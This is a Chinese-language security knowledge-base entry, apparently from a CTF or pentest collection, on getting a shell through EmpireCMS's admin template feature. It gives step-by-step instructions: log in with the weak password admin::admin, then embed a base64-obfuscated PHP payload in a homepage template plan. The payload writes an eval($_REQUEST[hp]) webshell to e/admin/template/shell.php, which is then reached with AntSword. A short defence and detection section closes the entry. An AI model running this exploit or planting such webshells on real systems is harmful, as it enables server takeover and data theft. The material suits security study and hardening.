---
id: web-php-rce-empirecms-admin-template-plan-php-webshell
title: 帝国CMS 后台模板功能写 PHP getshell：新增首页方案模板内容嵌入 PHP，启用后于 e/admin/template/ 生成 shell.php
type: scenario
domain: web
path: web/php/rce
technique: empirecms-admin-template-php-code-webshell
tags:
- php
- empirecms
- cms
- rce
- webshell
- backend
- template-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1062
  verified_at: '2026-12-11T04:40:27+08:00'
  notes: 已对照原文全文及14张图核对：/e/admin弱口令admin::admin、模板管理首页模板增加首页方案、payload base64解码为echo写shell.php、${(system)($aa)}触发、启用方案后e/admin/template/shell.php被AntSword连接（01图），步骤与PoC一致；base64已解码验证；无版本区间（原文7.5仅为目标版本）；无来源字段
url: /docs/web/php/rce/web-php-rce-empirecms-admin-template-plan-php-webshell/
draft: false
kb_aliases:
- 帝国CMS 后台 getshell
- 帝国CMS 模板写马
- 后台模板功能 RCE
- 首页方案模板 PHP
- e/admin/template shell.php
---

## 一句话结论

拿到帝国CMS后台管理员权限后，后台"模板 → 管理首页模板 → 增加首页方案"允许在模板内容中直接嵌入 PHP 代码，提交并启用该方案时模板会被解析执行，攻击者借此调用 `system()` 把一句话木马写到 `e/admin/template/shell.php`，随后用 AntSword 等连接即获得 webshell，进而读取服务器上的目标文件。

## 原理

- 帝国CMS 的模板体系支持 PHP 代码标签，后台模板管理接口把管理员提交的"模板内容"当作可编译的模板保存；"启用方案/生成页面"流程会编译并解析执行模板内容，其中的 PHP 代码以 Web 服务账号权限执行。
- 也就是说，后台的模板编辑功能本身就是一个代码执行入口：拥有后台权限等价于拥有 WebShell 能力。攻击者不需要再找上传点，直接在模板内容里嵌入 PHP 即可。
- 实例化利用时用 base64 隐藏明文命令，再用 `${(system)($aa)}` 这类变量函数写法触发 `system()`：解码后的字符串是 `echo '<?php eval($_REQUEST[hp]);'>shell.php`，在模板编译的工作目录（`e/admin/template/`）中执行 shell 重定向，把一句话木马落成 `.php` 文件。
- 之所以能成功：该套 CMS 的后台模板功能按设计允许执行 PHP（模板即代码），只要管理员口令被攻破（弱口令或凭据复用），后台到 RCE 之间不存在额外沙箱或签名校验。

## 触发条件

- 已获得帝国CMS后台管理员权限（本场景为 `/e/admin` 弱口令 `admin::admin`）。
- 后台"模板管理/首页方案"功能可用，模板目录（`e/admin/template/`）对 Web 账号可写。
- 目标 PHP 版本支持 payload 使用的变量函数/变量变量语法。

## 利用步骤

1. 访问 `/e/admin`，用弱口令（如 `admin::admin`）登录后台。
2. 进入"模板"→"管理首页模板"→"增加首页方案"。
3. 在模板内容处粘贴 PHP payload（见 PoC），提交保存。
4. 点击"启用此方案"，模板被解析执行，`e/admin/template/shell.php` 被写入。
5. 用菜刀/AntSword 连接 `http://target/e/admin/template/shell.php`，连接密码为 payload 中 `eval($_REQUEST[hp])` 的 `hp`。
6. 以 Web 权限执行命令、读取 flag（如 `/tmp` 目录下的目标文件），再按需本地提权。

## PoC

```php
<?php
$aa = base64_decode('ZWNobyAnPD9waHAgZXZhbCgkX1JFUVVFU1RbaHBdKTsnPnNoZWxsLnBocA==');
${(system)($aa)};
?>
```

base64 解码结果：`echo '<?php eval($_REQUEST[hp]);'>shell.php`；`${(system)($aa)}` 触发 `system()` 执行该命令，在 `e/admin/template/` 下生成 `shell.php`。

## 变体与关联

- 其他帝国CMS后台 getshell 路径：备份/恢复功能写马、后台 SQL 执行 `INTO OUTFILE`、模型导入 mod 文件写 PHP、ebak 备份目录配置注入——均为不同入口但同属"后台功能 → 代码/文件写入"类。
- 通用模式：任何允许管理员编辑 PHP 模板/主题的 CMS（WordPress 主题编辑器、DedeCMS 模板等）在后台失陷后都可直接升级为 RCE；防御重点是后台访问控制而非文件上传过滤。
- 关联：[[web-generic-file-upload-empirecms-model-import-mod-php-rce]]、[[web-php-rce-empirecms-admin-sql-exec-dorunquery-into-outfile]]、[[web-php-rce-empirebak-backup-tablename-config-injection]]。

## 检测与防御

- 强口令 + 后台二次认证/来源限制；避免 `admin::admin` 之类默认弱口令，定期轮换。
- 后台模板编辑功能最小化授权，生产环境禁用在线模板编辑或将其指向只读目录；`e/admin/template/` 等目录设为不可写或移出 Web 根。
- 监控 `e/admin/`、模板目录下新增的 `.php` 文件与模板内容中的 `<?php`、`system`、`base64_decode`、`eval` 等特征；Web 日志中后台登录后的模板保存/启用请求可作为关联线索。
